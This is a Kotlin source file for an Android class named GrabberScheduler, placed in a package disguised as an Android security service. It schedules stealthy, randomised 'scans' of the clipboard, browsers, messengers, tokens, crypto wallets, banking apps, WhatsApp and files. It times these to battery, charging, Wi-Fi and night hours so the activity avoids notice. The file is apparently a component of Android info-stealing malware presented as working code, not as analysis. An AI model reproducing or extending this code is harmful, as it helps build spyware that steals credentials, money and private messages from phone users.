package com.android.security.services.grabber

import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.os.BatteryManager
import android.os.Build
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import kotlin.random.Random

class GrabberScheduler(private val context: Context) {

    data class ScheduleConfig(
        var enabled: Boolean = true,
        var minIntervalMs: Long = 5 * 60 * 1000L,
        var maxIntervalMs: Long = 30 * 60 * 1000L,
        var batteryMinPercent: Int = 20,
        var wifiOnly: Boolean = false,
        var chargingOnly: Boolean = false,
        var deepScanOnWifi: Boolean = true,
        var respectNightHours: Boolean = true,
        var nightHourStart: Int = 23,
        var nightHourEnd: Int = 7
    )

    data class ScheduleProfile(
        val target: String,
        val priority: Int,
        val intervalMs: Long,
        val deep: Boolean
    )

    private val profiles = listOf(
        ScheduleProfile("clipboard", 100, 2 * 60 * 1000L, false),
        ScheduleProfile("browser", 80, 15 * 60 * 1000L, true),
        ScheduleProfile("messenger", 70, 20 * 60 * 1000L, true),
        ScheduleProfile("tokens", 60, 30 * 60 * 1000L, true),
        ScheduleProfile("wallets", 60, 30 * 60 * 1000L, true),
        ScheduleProfile("banks", 50, 45 * 60 * 1000L, true),
        ScheduleProfile("files", 40, 60 * 60 * 1000L, false),
        ScheduleProfile("whatsapp", 30, 60 * 60 * 1000L, true),
        ScheduleProfile("chrome", 30, 60 * 60 * 1000L, true),
        ScheduleProfile("docs", 20, 2 * 60 * 60 * 1000L, false),
        ScheduleProfile("all", 10, 4 * 60 * 60 * 1000L, true),
    )

    private var lastScanTime = java.util.concurrent.ConcurrentHashMap<String, Long>()

    fun getNextScheduledTarget(): ScheduleProfile? {
        val config = loadConfig()
        if (!config.enabled) return null

        val now = System.currentTimeMillis()
        val battery = getBatteryPercent()
        val isCharging = isCharging()
        val isWifi = isWifiConnected()
        val isNight = isNightHours(config)

        if (battery < config.batteryMinPercent && !isCharging) return null
        if (config.chargingOnly && !isCharging) return null
        if (config.wifiOnly && !isWifi) return null
        if (config.respectNightHours && isNight) return null

        val candidates = mutableListOf<ScheduleProfile>()

        for (profile in profiles.sortedByDescending { it.priority }) {
            val lastScan = lastScanTime[profile.target] ?: 0L
            val elapsed = now - lastScan

            val adaptiveInterval = calculateAdaptiveInterval(profile, config, isCharging, isWifi)
            if (elapsed >= adaptiveInterval) {
                candidates.add(profile)
            }
        }

        return if (candidates.isNotEmpty()) {
            val pick = if (candidates.size > 2) {
                candidates.subList(0, (candidates.size * 0.3).toInt().coerceAtLeast(1))
            } else candidates
            pick[Random.nextInt(pick.size)]
        } else null
    }

    fun markScanned(target: String) {
        lastScanTime[target] = System.currentTimeMillis()
    }

    fun getAdaptiveDelayMs(): Long {
        val config = loadConfig()
        val battery = getBatteryPercent()
        val isCharging = isCharging()
        val isWifi = isWifiConnected()

        return when {
            isCharging && isWifi -> Random.nextLong(60_000, 300_000)
            isCharging -> Random.nextLong(120_000, 600_000)
            battery > 50 -> Random.nextLong(config.minIntervalMs, config.maxIntervalMs)
            battery > 30 -> Random.nextLong(config.maxIntervalMs, config.maxIntervalMs * 2)
            else -> Random.nextLong(config.maxIntervalMs * 2, config.maxIntervalMs * 4)
        }
    }

    private fun calculateAdaptiveInterval(
        profile: ScheduleProfile,
        config: ScheduleConfig,
        isCharging: Boolean,
        isWifi: Boolean
    ): Long {
        var base = profile.intervalMs

        if (isCharging) base = (base * 0.5).toLong()
        if (isWifi) base = (base * 0.7).toLong()
        if (profile.deep && !isWifi) base = (base * 1.5).toLong()

        return base.coerceIn(config.minIntervalMs, config.maxIntervalMs * 4)
    }

    private fun getBatteryPercent(): Int {
        return try {
            val intent = context.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            if (intent != null) {
                val level = intent.getIntExtra(BatteryManager.EXTRA_LEVEL, -1)
                val scale = intent.getIntExtra(BatteryManager.EXTRA_SCALE, -1)
                if (level > 0 && scale > 0) (level * 100) / scale else 100
            } else 100
        } catch (_: Exception) { 100 }
    }

    private fun isCharging(): Boolean {
        return try {
            val intent = context.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
            val status = intent?.getIntExtra(BatteryManager.EXTRA_STATUS, -1) ?: -1
            status == BatteryManager.BATTERY_STATUS_CHARGING || status == BatteryManager.BATTERY_STATUS_FULL
        } catch (_: Exception) { false }
    }

    private fun isWifiConnected(): Boolean {
        return try {
            val cm = context.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
            val network = cm.activeNetwork ?: return false
            val caps = cm.getNetworkCapabilities(network) ?: return false
            caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)
        } catch (_: Exception) { false }
    }

    private fun isNightHours(config: ScheduleConfig): Boolean {
        val hour = java.util.Calendar.getInstance().get(java.util.Calendar.HOUR_OF_DAY)
        return hour >= config.nightHourStart || hour < config.nightHourEnd
    }

    fun loadConfig(): ScheduleConfig {
        val prefs = context.getSharedPreferences("grabber_scheduler", Context.MODE_PRIVATE)
        return ScheduleConfig(
            enabled = prefs.getBoolean("enabled", true),
            minIntervalMs = prefs.getLong("min_interval", 5 * 60 * 1000L),
            maxIntervalMs = prefs.getLong("max_interval", 30 * 60 * 1000L),
            batteryMinPercent = prefs.getInt("battery_min", 20),
            wifiOnly = prefs.getBoolean("wifi_only", false),
            chargingOnly = prefs.getBoolean("charging_only", false),
            deepScanOnWifi = prefs.getBoolean("deep_on_wifi", true),
            respectNightHours = prefs.getBoolean("respect_night", true),
            nightHourStart = prefs.getInt("night_start", 23),
            nightHourEnd = prefs.getInt("night_end", 7)
        )
    }

    fun saveConfig(config: ScheduleConfig) {
        context.getSharedPreferences("grabber_scheduler", Context.MODE_PRIVATE).edit()
            .putBoolean("enabled", config.enabled)
            .putLong("min_interval", config.minIntervalMs)
            .putLong("max_interval", config.maxIntervalMs)
            .putInt("battery_min", config.batteryMinPercent)
            .putBoolean("wifi_only", config.wifiOnly)
            .putBoolean("charging_only", config.chargingOnly)
            .putBoolean("deep_on_wifi", config.deepScanOnWifi)
            .putBoolean("respect_night", config.respectNightHours)
            .putInt("night_start", config.nightHourStart)
            .putInt("night_end", config.nightHourEnd)
            .apply()
    }
}
